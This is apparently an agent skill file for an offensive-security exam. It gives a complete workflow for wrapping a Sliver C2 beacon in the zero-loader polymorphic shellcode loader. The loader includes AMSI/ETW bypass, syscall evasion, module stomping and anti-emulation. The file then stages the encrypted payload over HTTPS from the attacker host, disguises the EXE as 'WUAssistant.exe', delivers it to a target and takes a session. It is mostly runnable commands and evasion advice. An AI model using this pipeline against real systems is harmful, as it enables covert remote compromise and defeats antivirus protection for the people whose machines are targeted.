---
name: payload-zero-loader
description: >-
  OSAI exam payload-packing skill: zero-loader polymorphic x64 shellcode
  loader packed around a Sliver beacon. The Kali driver generates the .bin and
  raises an operator request; the Windows dev VM build steps are OPERATOR-MANUAL
  (3.2-3.3). Covers the two-machine layout, the mandatory RWX flag for Sliver,
  HTTPS staging, and stealth notes. Converted from reference/zero-loader-usage.md
  (canonical version now lives here).
---

# Payload packing - zero-loader + Sliver

Authorized OSAI exam use only. Work only against assigned targets.
Source: https://github.com/xAL6/zero-loader (README + build.bat + Encrypt.py
verified 2026-12-25). Tool locations (repo clone path, VS install): fill in
`collection/tools-locations.md` before the exam.

## 1. What it is (one paragraph)

Polymorphic x64 Windows shellcode loader (C + MASM, zero CRT). The EXE never
embeds the payload: at runtime it downloads an encrypted `payload.dat` over
HTTPS (self-signed certs OK - built-in bypass), decrypts in memory
(Chaskey-12 CTR), decompresses (LZNT1), and executes via module stomping into
a legitimate DLL's `.text` (fallbacks: ghostly/phantom hollowing, private
RW->RX last resort). Evasion per build: indirect syscalls from clean
`\KnownDlls\ntdll.dll`, patchless AMSI/ETW bypass (hardware breakpoints), call
stack spoofing, fiber execution (no new thread), anti-emulation prologue, and
full polymorphism - every Encrypt.py + build.bat run produces a unique binary.

## 2. Two machines, two Kali IPs

- **Kali** - on the OSAI network AND the local LAN:
  - `<KALI_OSAI_IP>` - OSAI/target network (usually `tun0`). The ONLY address
    baked into payloads (staging URL, C2 endpoint).
  - `<KALI_LOCAL_IP>` - local LAN shared with the Windows dev VM. scp transfers
    only - never appears in a payload.
- **Windows dev VM** - local LAN only, NEVER on the OSAI network. It only
  builds: pull `beac.bin` from Kali, run `Encrypt.py` + `build.bat`, push
  artifacts back. Requirements: Windows 10/11 x64, VS 2022+ (MSVC + ml64),
  Python 3.x, zero-loader repo cloned (path in tools-locations), scp available.
  **These steps are OPERATOR-MANUAL** - the Kali agent cannot reach this VM
  (AGENTS.md: the operator runs commands the driver cannot access); see 3.2.

```
Kali: beac.bin --scp--> Windows: Encrypt.py + build.bat --scp--> Kali: payload.dat + WUAssistant.exe
(scp both ways uses <KALI_LOCAL_IP>; every address baked into a payload is <KALI_OSAI_IP>)
```

## 3. Workflow

### 3.1 Kali - listener + beacon shellcode

```
sliver > mtls
sliver > generate beacon --mtls <KALI_OSAI_IP>:8888 --os windows --arch amd64 --format shellcode --seconds 60 --jitter 30 --save . -N beac
```

Produces `beac.bin` in the sliver console's working directory.

### 3.2 Kali driver - raise an OPERATOR REQUEST (the agent stops here)

The Kali agent cannot access the Windows dev VM, so everything in 3.3 is
OPERATOR-MANUAL. The driver raises the request through two channels:

1. **Activity log** - this surfaces on the dashboard's Live Activity Feed on
   your Windows host (Mission Control parses `activity-log-*.md`):

   ```text
   ### [<YYYY-MM-DD HH:MM>] OPERATOR ACTION REQUIRED - pack beacon on dev VM [INFO]
   - **Action**: <one line - what is needed and why>
   - **Command**: <the manual command block from 3.3, verbatim>
   ```

2. **`operator-request.md` at the shared exam root** (same folder as
   `targets.txt`) - same command block plus what to confirm back. The driver
   then polls for `~/stage/WUAssistant.exe` + a `200` from the staging
   self-test before resuming (3.4). Mark the request done by deleting the file
   or setting `STATUS: done`.

Note: the dashboard's nudge console is operator->agent only - there is no
agent->operator popup today. The activity-feed entry + `operator-request.md`
are the notification channels.

### 3.3 OPERATOR-MANUAL - build + stage (you run these, not the agent)

Kali first (once):

```bash
mkdir -p ~/stage
```

Windows dev VM (**cmd.exe**, inside the zero-loader repo root):

```cmd
scp <KALI_USER>@<KALI_LOCAL_IP>:<SLIVER_CONSOLE_DIR>/beac.bin .
python Encrypt.py beac.bin --url https://<KALI_OSAI_IP>:8443/payload.dat
set CFLAGS_EXTRA=/DRWX_SHELLCODE
build.bat
scp payload.dat WUAssistant.exe <KALI_USER>@<KALI_LOCAL_IP>:~/stage/
```

- The Encrypt.py URL MUST use `<KALI_OSAI_IP>`, NOT `<KALI_LOCAL_IP>` - the
  target fetches it over the OSAI network. The dev VM cannot reach that URL;
  expected, never "fix" it. Writes `payload.dat` + auto-generated `Payload.h`
  (never edit); `--out <FILE>` overrides the output name.
- `RWX_SHELLCODE` is REQUIRED - Sliver implants are Go-based and need RWX
  pages. `set` does not export the variable in PowerShell - use cmd.exe.
- Re-run the Encrypt.py + build.bat pair for every delivery - each run is a
  brand-new binary (polymorphism is the point).
- scp fallback: `python3 -m http.server 8000` on Kali in the beac.bin
  directory, download from Windows via browser/PowerShell.

Kali - start HTTPS staging:

```bash
cd ~/stage
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 30 -nodes -subj "/CN=cdn-update.net"
openssl s_server -accept 8443 -key key.pem -cert cert.pem -WWW
curl -k https://<KALI_OSAI_IP>:8443/payload.dat -o /dev/null -w '%{http_code}\n'
```

The self-test must return `200`. The target fetches
`https://<KALI_OSAI_IP>:8443/payload.dat`; the file must be up BEFORE the
target runs the EXE - no download, no execution. Then mark the operator
request done (or let the driver's poll succeed).

### 3.4 Kali driver resumes - deliver + beacon -> session

1. Confirm `~/stage/WUAssistant.exe` + `~/stage/payload.dat` exist and the
   staging self-test returns `200` (or the operator marked the request done).
2. Deliver `WUAssistant.exe` (on Kali) to the target and run it.
3. `sliver > beacons` shows the first check-in (up to `--seconds 60` wait).
4. `use <BEACON_ID>` then `interactive` - full flow in `collection/c2-sliver.md`.

## Stealth notes

- Rebuild for every delivery (fresh keys/nonces/metadata each time); never
  reuse one packed binary across targets.
- Alternative packer source: your `for-osep` repo (path in
  `collection/tools-locations.md`) has C# AES shellcode runners under
  `aes-loaders/` - compile from source on Kali (`mcs`) with a fresh
  `encrypt-buf.ps1` key per build. Zero-loader above remains the canonical
  exam pipeline.
- Never run prebuilt payload buffers from any public repo raw on an exam
  target - they are signatured. Only freshly built/packed payloads.
- The loader bails inside Defender's emulator (anti-emulation prologue) -
  if a target silently does nothing, that is a possible cause, not a broken
  build; check staging reachability first (3.3 self-test).
- Optional variants exist (DLL sideloading via `SideloadGen.py` +
  `build.bat sideload`, local web console) - not needed for the minimal exam
  workflow; see the upstream README if a target demands them.

## Troubleshooting

- Loader runs but no beacon and no fetch in the s_server console: staging URL
  was baked with `<KALI_LOCAL_IP>` - rebuild from 3.3 with `<KALI_OSAI_IP>`.
- Staged and ran but no check-in: mtls endpoint wrong or listener down -
  verify `jobs` and `--mtls <KALI_OSAI_IP>:8888`.
- scp fails: transfers must use `<KALI_LOCAL_IP>` - the OSAI IP is not
  reachable from the LAN side.
- Suspect AV/emulation: rebuild with `DEBUG` (logs to `debug.log`, skips
  anti-analysis) or regenerate a fresh binary (re-run 3.3).
